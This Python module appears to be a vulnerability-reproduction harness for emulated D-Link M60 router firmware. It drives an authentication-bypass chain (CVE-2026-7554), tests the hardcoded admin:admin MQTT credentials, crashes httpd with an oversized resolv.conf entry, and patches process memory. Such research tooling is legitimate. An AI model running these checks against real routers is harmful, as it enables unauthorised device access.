"""Reviewed M60 runtime-state keep scenarios (A1 1.20.B02, firmware-scoped).

These scenarios turn the one-off 2026-12-25 VM experiments into repeatable
checks.  They are deliberately kept next to the existing M60 scenario adapter
because all addresses, csman keys and JSON keys below are M60-specific.

The four reviewed checks:

* sub_4D430: synthetic topology_json + four csman TLV list records, then
  GetClientInfo must return a populated ClientInfo.
* sub_91B20: the same topology_json shape, then GetMeshSettings must return
  MeshNode/MacAddress=ALMAC_TEST_AA.
* sub_A2FA0: the GetUplinkInterface action is reachable only in modes
  1/2/512 (mask 0x203); a 160+ char nameserver token in /etc/resolv.conf
  crashes the sub_A2C80 path.  This scenario uses the explicit mode harness.
* sub_7A660: GetTR069Settings is absent from the mode-mask action list; the
  expected result is that all 16 one-nibble HMAC prefixes are rejected.

Nothing here is a generic trigger recipe.  Every state write is explicit in
the result and mode/address use is M60-scoped.
"""
from __future__ import annotations

import argparse
import contextlib
import hashlib
import http.client
import json
import socket
import struct
import subprocess
import time
from pathlib import Path

from mango.dynamic import m60_dhmapi
from mango.dynamic import m60_scenarios
from mango.dynamic.m60_scenarios import (
    M60HarnessSession,
    _find_qemu_httpd_pids,
    _guest_bias,
)

CSMAN_MAGICS = (0xE45F5343, 0xB1CF5343)  # 1.20.B02 and 1.12.B01
CSMAN_HEADER = 16
CSMAN_TRAILER = 4

TOPOLOGY_AL_MAC = "ALMAC_TEST_AA"
TOPOLOGY_IFACE_MAC = "AA:BB:CC:DD:EE:FF"
TOPOLOGY_4D430_AL_MAC = "AA:BB:CC:DD:EE:01"
TOPOLOGY_MEDIUM = "Ethernet"

CSMAN_LIST_RECORDS_4D430 = (
    (0x80C90001, TOPOLOGY_IFACE_MAC.encode("ascii")),
    (0x80C90003, b"MESH_NAME"),
    (0x80C70101, TOPOLOGY_IFACE_MAC.encode("ascii")),
    (0x80C70102, b"1"),
)

CSMAN_VALUE_LEN = 33

PROFILES = {
    "1.20.B02": {
        "name": "D-Link M60 A1 1.20.B02",
        "httpd_sha256": "a9062879a448dc756ca6319ef6f1432e0b41c83dd693fce4ef369c1f1ad69f9d",
        "mode_patch_guest": 0x3EE50,
        "mode_anchor_guest": 0xE65A8,
        "action_mask": 0x203,
    },
    "1.12.B01": {
        "name": "D-Link M60 A1 1.12.B01",
        "httpd_sha256": "5dd2f80d15a8607b712409d65cb25a2037e4b0459b3de5252acdf794419430dd",
        "mode_patch_guest": 0x3D270,
        "mode_anchor_guest": 0xC8BE8,
        "action_mask": 0x203,
    },
}
DEFAULT_PROFILE = PROFILES["1.20.B02"]


def detect_profile(rootfs) -> dict:
    """Select the reviewed per-version mode/address profile by httpd hash."""
    root = Path(rootfs).resolve()
    httpd = root / "usr" / "bin" / "httpd"
    actual = hashlib.sha256(httpd.read_bytes()).hexdigest()
    for profile in PROFILES.values():
        if actual == profile["httpd_sha256"]:
            return profile
    raise ValueError(f"unreviewed M60 httpd SHA256: {actual} ({httpd})")


def topology_payload(*, al_mac: str = TOPOLOGY_AL_MAC,
                     iface: str | None = None,
                     medium: str = TOPOLOGY_MEDIUM) -> dict:
    """Build the exact topology_json object accepted by M60 sub_4D430."""
    iface = iface or TOPOLOGY_IFACE_MAC
    return {
        "topology information": [
            {
                "AL MAC": al_mac,
                "BH Info": [
                    {
                        "connected iface addr": iface,
                        "Backhaul Medium Type": medium,
                    }
                ],
            }
        ]
    }


def topology_json(*, al_mac: str = TOPOLOGY_AL_MAC,
                  iface: str | None = None,
                  medium: str = TOPOLOGY_MEDIUM) -> str:
    return json.dumps(topology_payload(al_mac=al_mac, iface=iface,
                                       medium=medium), separators=(",", ":"))


def csman_records_blob(records=CSMAN_LIST_RECORDS_4D430) -> bytes:
    """Encode the reset.dat TLV records used to populate the mesh lists."""
    out = bytearray()
    for key, value in records:
        if isinstance(value, str):
            value = value.encode("utf-8")
        value = value.ljust(CSMAN_VALUE_LEN, b"\0")[:CSMAN_VALUE_LEN]
        out += struct.pack("<IH", int(key), len(value)) + value
    return bytes(out)


def append_reset_dat_records(data: bytes, records=CSMAN_LIST_RECORDS_4D430) -> bytes:
    """Insert csman reset.dat TLV records before the trailing u32.

    The file is header(16) + TLV sequence + trailing u32.  Both u32 size
    fields at header offsets 4 and 12 are increased by the number of bytes
    inserted.  No checksum is present in the observed 1.20.B02 file (last
    four bytes were zero).
    """
    if len(data) < CSMAN_HEADER + CSMAN_TRAILER:
        raise ValueError("reset.dat too short for csman TLV header")
    magic = struct.unpack_from("<I", data, 0)[0]
    if magic not in CSMAN_MAGICS:
        raise ValueError(f"unexpected csman reset.dat magic {magic:#x}")
    old_size = struct.unpack_from("<I", data, 4)[0]
    old_size2 = struct.unpack_from("<I", data, 12)[0]
    if old_size != old_size2:
        raise ValueError("csman reset.dat has mismatched header sizes")
    if old_size != len(data) - CSMAN_HEADER:
        raise ValueError(
            f"reset.dat size field {old_size} != file size minus header "
            f"{len(data) - CSMAN_HEADER}"
        )
    extra = csman_records_blob(records)
    payload = data[:CSMAN_HEADER] + data[CSMAN_HEADER:-CSMAN_TRAILER] + extra \
        + data[-CSMAN_TRAILER:]
    out = bytearray(payload)
    new_size = old_size + len(extra)
    struct.pack_into("<I", out, 4, new_size)
    struct.pack_into("<I", out, 12, new_size)
    return bytes(out)


def mode_patch_bytes(mode_value: int) -> bytes:
    """MOV W0,#mode_value ; RET (AArch64 little endian), for M60 sub_3EE50."""
    if not 0 <= int(mode_value) <= 0xFFFF:
        raise ValueError("mode value must fit a 16-bit immediate")
    return struct.pack("<I", 0x52800000 | (int(mode_value) << 5)) + b"\xc0\x03\x5f\xd6"


def patch_mode_value(pid: int, mode_value: int, *, profile=None) -> dict:
    """Temporary explicit-harness write of a M60 mode value before login."""
    profile = profile or DEFAULT_PROFILE
    bias = _guest_bias(pid, m60_scenarios.MODE_ANCHOR,
                       profile["mode_anchor_guest"])
    address = bias + profile["mode_patch_guest"]
    after = mode_patch_bytes(mode_value)
    with open(f"/proc/{pid}/mem", "r+b", 0) as memory:
        memory.seek(address)
        before = memory.read(8)
        allowed = (m60_scenarios.MODE_PATCH_BEFORE,
                   m60_scenarios.MODE_PATCH_AFTER)
        if before not in allowed:
            raise RuntimeError(
                f"unexpected M60 mode-patch bytes at {bias:#x}+0x3ee50: "
                f"{before.hex()}"
            )
        memory.seek(address)
        memory.write(after)
        memory.flush()
        memory.seek(address)
        if memory.read(8) != after:
            raise RuntimeError("failed to write M60 mode patch")
    return {"kind": "m60_mode_patch_value", "harness_assisted": True,
            "profile": profile["name"],
            "guest_base": hex(bias), "address": hex(profile["mode_patch_guest"]),
            "before_hex": before.hex(), "after_hex": after.hex(),
            "mode_value": int(mode_value)}


def _base_url(session: M60HarnessSession) -> str:
    return f"http://{session.host}:{session.port}"


def _auth(session: M60HarnessSession, timeout: float):
    """Login chain and auth-bypass material for the four reviewed actions."""
    client = m60_dhmapi.DHMAPIExploit(_base_url(session), timeout)
    deadline = time.monotonic() + max(30.0, timeout * 3)
    uid = client.login_request(deadline)
    _, keystream = client.harvest_device_settings_and_keystream(uid, deadline)
    return client, uid, keystream, deadline


def _protected_call(client, uid, keystream, deadline, action):
    body = m60_dhmapi.soap(f"<{action}></{action}>")
    return client.call_protected(uid, keystream, action, body, deadline)


@contextlib.contextmanager
def _backup_file(path: Path):
    old = path.read_bytes() if path.exists() else None
    try:
        yield old
    finally:
        if old is None:
            try:
                path.unlink()
            except OSError:
                pass
        else:
            path.write_bytes(old)


def _scenario_sub_91b20(session: M60HarnessSession, timeout: float,
                        profile=None) -> dict:
    topology = Path(session.root) / "tmp" / "topology_json"
    with _backup_file(topology):
        topology.write_text(topology_json(al_mac=TOPOLOGY_AL_MAC), encoding="utf-8")
        client, uid, keystream, deadline = _auth(session, timeout)
        _, status, _, resp = _protected_call(client, uid, keystream, deadline,
                                             "GetMeshSettings")
    passed = (status == 200 and b"<MacAddress>ALMAC_TEST_AA</MacAddress>" in resp
              and b"<MeshRole>Root</MeshRole>" in resp)
    return {"scenario": "sub_91B20-get-mesh-settings",
            "function": "sub_91B20", "passed": passed, "status": "dynamic-hit" if passed
            else "no-hit", "http": status, "body_len": len(resp),
            "evidence": "GetMeshSettings response MeshNode MacAddress=ALMAC_TEST_AA",
            "state": {"topology_json": str(topology), "al_mac": TOPOLOGY_AL_MAC}}


def _scenario_sub_4d430(session: M60HarnessSession, timeout: float,
                        profile=None) -> dict:
    topology = Path(session.root) / "tmp" / "topology_json"
    with _backup_file(topology):
        topology.write_text(topology_json(al_mac=TOPOLOGY_4D430_AL_MAC,
                                          iface=TOPOLOGY_IFACE_MAC), encoding="utf-8")
        client, uid, keystream, deadline = _auth(session, timeout)
        _, status, _, resp = _protected_call(client, uid, keystream, deadline,
                                             "GetClientInfo")
    passed = (status == 200 and b"<ClientInfo>" in resp
              and f"<MacAddress>{TOPOLOGY_IFACE_MAC}</MacAddress>".encode() in resp)
    return {"scenario": "sub_4D430-get-client-info",
            "function": "sub_4D430", "passed": passed,
            "status": "dynamic-hit" if passed else "no-hit",
            "http": status, "body_len": len(resp),
            "evidence": "ClientInfo has MacAddress=AA:BB:CC:DD:EE:FF / Type=LAN_MeshExtender",
            "state": {"topology_json": str(topology),
                      "csman_list_records": [
                          [hex(key), str(value)] for key, value in CSMAN_LIST_RECORDS_4D430
                      ]}}


def _scenario_sub_a2fa0(session: M60HarnessSession, timeout: float,
                        profile=None) -> dict:
    time.sleep(0.3)  # let the qemu process settle before reading /proc maps
    pids = _find_qemu_httpd_pids()
    if not pids:
        raise RuntimeError("no M60 qemu httpd pid for mode patch")
    profile = profile or DEFAULT_PROFILE
    patch = patch_mode_value(pids[0], 2, profile=profile)
    client, uid, keystream, deadline = _auth(session, timeout)
    resolv = Path(session.root) / "etc" / "resolv.conf"
    mode_evidence = {"mode": 2, "mode_harness": patch}
    with _backup_file(resolv):
        resolv.write_text("nameserver " + "A" * 160 + "\n", encoding="utf-8")
        try:
            _protected_call(client, uid, keystream, deadline, "GetUplinkInterface")
            crashed = False
            detail = "request returned (no crash)"
        except Exception as exc:  # http.client.RemoteDisconnected
            crashed = (isinstance(exc, http.client.RemoteDisconnected)
                       or "Remote end closed connection" in str(exc)
                       or "Connection reset" in str(exc))
            detail = f"{type(exc).__name__}: {exc}"
    return {"scenario": "sub_A2FA0-get-uplink-resolv-crash",
            "function": "sub_A2FA0", "passed": crashed,
            "status": "crash-confirmed" if crashed else "no-crash",
            "http": "closed-without-response" if crashed else 200,
            "evidence": detail, "state": {"resolv_token": "A" * 160, **mode_evidence},
            "note": "harness-assisted: pre-login mode-return patch value 2 + "
                    "write /etc/resolv.conf; not HTTP attacker input"}


def _scenario_sub_7a660(session: M60HarnessSession, timeout: float,
                        profile=None) -> dict:
    client, uid, keystream, deadline = _auth(session, timeout)
    try:
        _protected_call(client, uid, keystream, deadline, "GetTR069Settings")
        reached = True
        detail = "unexpected prefix hit (action accepted)"
    except RuntimeError as exc:
        reached = "no one-nibble prefix accepted" not in str(exc)
        detail = str(exc)
    return {"scenario": "sub_7A660-action-entry-check",
            "function": "sub_7A660", "passed": not reached,
            "status": "unreachable" if not reached else "unexpected-entry",
            "evidence": detail[:500],
            "note": "GetTR069Settings absent from off_134810 mode mask; HNAP 404"}


M60_MQTT_CONFIG = (
    "user root\nport 1883\nallow_anonymous false\n"
    "password_file /etc/emDaemon/passwd\n"
)
M60_MQTT_PASSWD = "admin:admin\n"


def mqtt_connect_packet(client_id: str, username: str | None = None,
                        password: str | None = None) -> bytes:
    """Minimal MQTT 3.1.1 CONNECT packet for the CVE-2026-125086 check."""
    def mqtt_string(value: str) -> bytes:
        raw = value.encode("utf-8")
        return len(raw).to_bytes(2, "big") + raw
    flags = 0x02
    payload = mqtt_string(client_id)
    if username is not None:
        flags |= 0x80
        payload += mqtt_string(username)
    if password is not None:
        flags |= 0x40
        payload += mqtt_string(password)
    body = mqtt_string("MQTT") + bytes([4, flags]) + (60).to_bytes(2, "big") + payload
    return bytes([0x10, len(body)]) + body


def _mqtt_probe(host: str, port: int, *, username=None, password=None,
                 timeout=5.0) -> dict:
    packet = mqtt_connect_packet("x", username, password)
    with socket.create_connection((host, port), timeout=timeout) as sock:
        sock.settimeout(timeout)
        sock.sendall(packet)
        data = sock.recv(16)
    if len(data) >= 4 and data[0] == 0x20:
        return {"connack_hex": data[:4].hex(" "), "return_code": data[3],
                "accepted": data[3] == 0}
    return {"connack_hex": data.hex(" "), "return_code": None, "accepted": False}


def _wait_tcp(host: str, port: int, timeout: float) -> bool:
    deadline = time.monotonic() + timeout
    while time.monotonic() < deadline:
        try:
            with socket.create_connection((host, port), timeout=0.2):
                return True
        except OSError:
            time.sleep(0.05)
    return False


def _scenario_cve_2026_125086(root, timeout: float, profile=None) -> dict:
    """Start the shipped 1.12.B01 mosquitto with commander-derived credentials
    and verify CONNACK for admin/admin vs wrong/anonymous credentials."""
    root = Path(root).resolve()
    qemu = root / "qemu-aarch64-static"
    mosquitto = root / "usr" / "sbin" / "mosquitto"
    confdir = root / "var" / "volatile" / "emDaemonConf"
    confdir.mkdir(parents=True, exist_ok=True)
    conf = confdir / "mosquitto.conf"
    passwd = confdir / "passwd"
    with _backup_file(conf), _backup_file(passwd):
        conf.write_text(M60_MQTT_CONFIG, encoding="utf-8")
        passwd.write_text(M60_MQTT_PASSWD, encoding="utf-8")
        proc = subprocess.Popen(
            [str(qemu), "-L", str(root), str(mosquitto),
             "-c", "/etc/emDaemon/mosquitto.conf", "-v"],
            stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
        try:
            if not _wait_tcp("127.0.0.1", 1883, max(2.0, timeout)):
                raise RuntimeError("shipped mosquitto did not listen on 127.0.0.1:1883")
            good = _mqtt_probe("127.0.0.1", 1883, username="admin", password="admin")
            wrong = _mqtt_probe("127.0.0.1", 1883, username="admin", password="wrong")
            anon = _mqtt_probe("127.0.0.1", 1883)
        finally:
            proc.terminate()
            try:
                proc.wait(timeout=3)
            except subprocess.TimeoutExpired:
                proc.kill()
    passed = good["return_code"] == 0 and wrong["return_code"] == 5 and anon["return_code"] == 5
    return {"scenario": "cve-2026-125086-mqtt-hardcoded-credentials",
            "function": "emDaemon MQTT Broker", "passed": passed,
            "status": "reproduced" if passed else "no-hit",
            "connack": {"admin_admin": good, "admin_wrong": wrong, "anonymous": anon},
            "evidence": "shipped mosquitto 2.0.14 accepts commander-derived admin/admin; wrong and anonymous get 0x05",
            "state": {"config": "user root; port1883; allow_anonymous false; password_file /etc/emDaemon/passwd",
                      "passwd": "admin:admin"},
            "note": "config/passwd written from commander-embedded strings; commander boot-time writer not run"}


def _scenario_cve_2026_7554(session: M60HarnessSession, timeout: float,
                            profile=None) -> dict:
    client, uid, keystream, deadline = _auth(session, timeout)
    _, status, _, resp = _protected_call(client, uid, keystream, deadline,
                                         "GetAdministrationSettings")
    result = m60_dhmapi.extract_xml_value(resp, "GetAdministrationSettingsResult") or ""
    passed = status == 200 and result == "OK"
    port = m60_dhmapi.extract_xml_value(resp, "RemoteMgtPort") or ""
    return {"scenario": "cve-2026-7554-dhmapi-auth-bypass",
            "function": "sub_3F750 (1.20.B02) / sub_3D9B0 (1.12.B01)",
            "cve": "CVE-2026-7554", "passed": passed,
            "status": "reproduced" if passed else "no-hit",
            "http": status, "body_len": len(resp),
            "evidence": f"GetAdministrationSettingsResult={result}; RemoteMgtPort={port}",
            "note": "auth bypass chain via login request + forged API-CONTENT; destructive password-change phase not run"}


SCENARIOS = {
    "sub_4D430": {"function": "sub_4D430", "run": _scenario_sub_4d430,
                   "needs_csman_lists": True},
    "sub_91B20": {"function": "sub_91B20", "run": _scenario_sub_91b20,
                   "needs_csman_lists": False},
    "sub_A2FA0": {"function": "sub_A2FA0", "run": _scenario_sub_a2fa0,
                   "needs_csman_lists": False},
    "sub_7A660": {"function": "sub_7A660", "run": _scenario_sub_7a660,
                   "needs_csman_lists": False},
    "cve-2026-7554": {"function": "CVE-2026-7554", "run": _scenario_cve_2026_7554,
                       "needs_csman_lists": False},
    "cve-2026-125086": {"function": "CVE-2026-125086",
                         "run": _scenario_cve_2026_125086,
                         "standalone": True},
}


def run_scenario(name: str, *, rootfs, host="192.168.0.1", port=80,
                 timeout=8.0, log=print) -> dict:
    if name not in SCENARIOS:
        raise KeyError(name)
    spec = SCENARIOS[name]
    root = Path(rootfs).resolve()
    profile = detect_profile(root)
    if spec.get("standalone"):
        result = spec["run"](root, timeout, profile)
        result["function"] = spec["function"]
        result["profile"] = profile["name"]
        result["harness"] = []
        result["runtime_state"] = {"kind": "m60_mqtt_standalone"}
        return result

    def prepare_hook(root_: Path) -> None:
        """Insert the csman list TLV records after stock csman data is copied."""
        reset = root_ / "tmp" / "csman" / "reset.dat"
        old = reset.read_bytes()
        reset.write_bytes(append_reset_dat_records(old))

    try:
        with M60HarnessSession(root, host=host, port=port, timeout=timeout,
                               log=log, pre_start=prepare_hook
                               if spec["needs_csman_lists"] else None) as session:
            result = spec["run"](session, timeout, profile)
            result["function"] = spec["function"]
            result["profile"] = profile["name"]
            result["harness"] = list(session.patches)
            result["runtime_state"] = session.runtime_state
    finally:
        # Restore the stock csman state even if a scenario assertion raised.
        if spec["needs_csman_lists"]:
            m60_scenarios.prepare_csman_runtime(root)
    return result


def main(argv=None) -> int:
    parser = argparse.ArgumentParser(description=__doc__)
    parser.add_argument("--rootfs", required=True)
    parser.add_argument("--host", default="192.168.0.1")
    parser.add_argument("--port", type=int, default=80)
    parser.add_argument("--timeout", type=float, default=8.0)
    parser.add_argument("--scenario", choices=[*SCENARIOS, "all"], default="all")
    args = parser.parse_args(argv)
    names = list(SCENARIOS) if args.scenario == "all" else [args.scenario]
    results = {}
    for name in names:
        results[name] = run_scenario(name, rootfs=args.rootfs, host=args.host,
                                      port=args.port, timeout=args.timeout)
    print(json.dumps(results, ensure_ascii=False, indent=2))
    return 0 if all(item.get("passed") for item in results.values()) else 1


if __name__ == "__main__":
    raise SystemExit(main())
